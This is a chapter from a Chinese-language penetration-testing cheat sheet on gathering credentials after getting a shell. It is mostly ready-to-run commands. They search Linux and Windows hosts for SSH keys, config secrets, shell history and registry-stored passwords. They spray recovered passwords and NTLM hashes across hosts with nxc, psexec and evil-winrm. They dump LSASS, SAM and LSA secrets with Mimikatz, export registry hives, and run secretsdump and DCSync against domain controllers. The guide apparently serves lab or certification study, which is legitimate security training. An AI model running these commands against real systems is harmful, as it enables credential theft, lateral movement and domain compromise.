# 6. Shell 後的憑證蒐集

<a id="sec-6"></a>

```text
home / Users → history → Web/DB config → backup/metadata
→ process/command line → tool profiles → credential reuse
→ lateral movement → 新主機重新枚舉
```

## 6.1 Linux：檔案、history、process

```bash
# 限定高價值副檔名，避免整棵目錄的雜訊
find /home /var/www /opt -type f \( -name 'id_rsa' -o -name '*.conf' -o \
  -name '*.ini' -o -name '*.env' -o -name '*.bak' -o -name '*.yml' \) 2>/dev/null
grep -RniE --include='*.conf' --include='*.ini' --include='*.env' \
  --include='*.yml' 'pass(word)?|pwd|secret|token|api[_-]?key' /home /var/www /opt 2>/dev/null

# shell history、hosts、程序 command line
cat ~/.bash_history 2>/dev/null
cat /etc/hosts
ps auxww
```

優先翻 SSH key、bash history、Web/DB config、`/etc/hosts`、process command line、NFS 與容器設定。找到 key 先 `chmod 600`，有 passphrase 才回到 [03. 密碼與憑證](03-credentials.md#sec-3) 做 `ssh2john`。

## 6.2 Windows：隱藏目錄、history、registry、profiles

`AppData` 通常是隱藏目錄。翻 Windows 使用者目錄時要用 `-Force`，或在檔案總管開啟 Hidden items。

```powershell
# 使用者目錄與隱藏檔案
Get-ChildItem C:\Users -Force
Get-ChildItem C:\Users -Include *.txt,*.ini,*.config,*.xml,*.kdbx,*.rdg -File -Recurse -Force -ErrorAction SilentlyContinue

# PowerShell history
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Get-Content "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -ErrorAction SilentlyContinue

# Windows credential manager / autologon
cmdkey /list
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

### RDCMan / RDP profiles

RDCMan 的 global settings 常見於：

```powershell
$rdcmanDir = "$env:LOCALAPPDATA\Microsoft\Remote Desktop Connection Manager"
Get-ChildItem $rdcmanDir -Force -ErrorAction SilentlyContinue
Get-ChildItem C:\Users -Filter RDCMan.settings -File -Recurse -Force -ErrorAction SilentlyContinue
Get-ChildItem C:\Users -Filter *.rdg -File -Recurse -Force -ErrorAction SilentlyContinue
```

檢查 `RDCMan.settings` 與相關 `*.rdg` 的 `userName`、`domain`、`password`、server name。密碼通常以 DPAPI/憑證加密寫入，XML 內不一定能直接閱讀。回到原使用者的 context 後可能還原成明文。把結果記成 `host` + `username` + `password`，再回測 SMB、WinRM、RDP、Web 與 DB。若使用 `SharpDPAPI` 的 `rdg` workflow，保留使用者 context、輸入檔與輸出證據。

### 其他 Windows 應用程式與 registry

```batch
:: PuTTY、WinSCP、RDP 連線紀錄與 VNC 設定
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s
reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers" /s
reg query "HKCU\Software\Microsoft\Terminal Server Client\Default" /s
reg query "HKLM\SOFTWARE\RealVNC" /s
reg query "HKLM\SOFTWARE\TightVNC" /s

:: 限定範圍搜尋 credential 關鍵字，再視時間擴大
reg query HKCU /f password /t REG_SZ /s
reg query HKCU /f pass /t REG_SZ /s
reg query HKCU /f pwd /t REG_SZ /s
```

`Mimikatz`、LSASS、`secretsdump` 只在具備必要權限且對主線有價值時使用。普通 user 先翻檔案、history、registry、RDCMan 與應用程式設定。

## 6.3 Credential loop：回收後完整驗證

每組新憑證都要分清 domain/local context，並讓掃描完整跑完。`nxc` 加上 `--continue-on-success`，避免第一個成功後漏掉後續主機。

```bash
# username 清單至少保留常見 local account，再加上枚舉結果
printf '%s\n' Administrator '<USER>' >> users.txt

# 明文 password：SMB shares 與 WinRM 都跑完整 targets
nxc smb <TARGETS> -u users.txt -p '<PASS>' --continue-on-success --shares
nxc winrm <TARGETS> -u users.txt -p '<PASS>' --continue-on-success

# Domain context 與 local context 分開測試
nxc smb <TARGETS> -u <USER> -p '<PASS>' -d '<DOMAIN>' --continue-on-success --shares
nxc smb <TARGETS> -u Administrator -p '<PASS>' --local-auth --continue-on-success --shares

# SSH / RDP / WinRM / DB 仍需逐項確認服務與權限
ssh <USER>@<IP>
xfreerdp3 /v:<IP> /u:<USER> /p:'<PASS>'
evil-winrm -i <IP> -u <USER> -p '<PASS>'
impacket-mssqlclient '<DOMAIN>/<USER>:<PASS>@<IP>' -windows-auth
```

若只有 NTLM hash：

```bash
# local Administrator hash。只在確認 local context 時使用
nxc smb <TARGETS> -u Administrator -H <NTLM> --local-auth --continue-on-success
impacket-psexec './Administrator@<TARGET>' -hashes ':<NTLM>'
evil-winrm -i <TARGET> -u Administrator -H <NTLM>
```

記錄每次結果：`valid credential`、`local admin`、`WinRM/RDP available`、`share readable`、`service unavailable` 或 `wrong context`。登入成功後，新主機仍要重新做最小枚舉，不要把 credential reuse 當成提權完成。

## 6.4 高權限 Windows credential tools

```text
普通 user → 檔案、history、registry、config、RDCMan
Local Admin/SYSTEM → SAM、LSA、LSASS、tickets
Domain Admin / replication rights → DCSync 或 secretsdump
```

先問這台主機值不值得 dump：是否有管理員、服務帳號或跳板使用者登入過？普通 user 跑
`sekurlsa` 通常只會得到 access denied。若 AV 擋工具，優先改用遠端 `secretsdump`、
registry hive 離線解析或已取得的明文／hash，不必死磕 Mimikatz。

### Mimikatz 用途對照

| 目標 | 前提 | 指令 | 主要輸出 |
| :--- | :--- | :--- | :--- |
| LSASS 登入資料 | Local Admin／SYSTEM，LSASS 可讀 | `sekurlsa::logonpasswords` | NTLM、登入過的 local/domain user |
| Kerberos key | Local Admin／SYSTEM，有 Kerberos session | `sekurlsa::ekeys` | AES、NTLM key |
| Kerberos ticket | Local Admin／SYSTEM | `sekurlsa::tickets /export` | `.kirbi`、SPN、有效期 |
| Local SAM | Local Admin／SYSTEM | `lsadump::sam` | local user NTLM |
| LSA secrets | Local Admin／SYSTEM | `lsadump::secrets` | service、autologon、cached secret |
| DCSync | 實際 replication rights | `lsadump::dcsync` | domain user NTLM/AES |

```powershell
.\mimikatz.exe "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "exit"
```

輸出判讀：

- `msv` 的 NTLM 常用於 PtH；SHA1／DPAPI 值不能直接拿去 SMB PtH。
- 新版 Windows 看不到 WDigest 明文很正常，不代表執行失敗。
- `.kirbi` 只對特定 user、service 與有效時間有用，注入後用 `klist` 驗證。
- DCSync 成立靠 replication ACL，不是「已經在某台主機當 Local Admin」。

### Mimikatz 被擋時

已是 Local Admin／SYSTEM 時，可匯出 registry hives 後拿回 Kali 解析：

```batch
reg save HKLM\SAM C:\Windows\Temp\sam.save
reg save HKLM\SYSTEM C:\Windows\Temp\system.save
reg save HKLM\SECURITY C:\Windows\Temp\security.save
```

```bash
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

DC 上的 `NTDS.dit` 另見 [AD 章節的 NTDS.dit 段落](05-active-directory.md#ntdsdit-dc-本機或-vss-後離線解析)。
這裡只保留判斷：取得資料庫檔案後用 `-ntds ... -system ... LOCAL` 離線解析；
`-just-dc` 則是 DRSUAPI／DCSync，兩者不要混用。兩條路徑都要記錄權限前提、來源、
取得方式與原始輸出。

常見失敗：

```text
privilege::debug 失敗      → shell 未提升、架構不符或 token 不足
sekurlsa Access Denied     → 非 SYSTEM/admin、x86/x64 不符、LSASS PPL
沒有高價值 credential     → 該 user 沒登入過；查 quser/qwinsta/session，換高價值主機
PtH 成功但不能拿 shell    → credential 有效但不是 local admin，或服務不可用
DCSync Access Denied      → replication ACL 不成立，回 BloodHound/ACL 路徑
```

只有在 DC 或已確認具備 DCSync 權限時，才使用 `impacket-secretsdump -just-dc`。所有輸出都記下
來源主機、工具、帳號 context 與取得時間，再逐一回測。
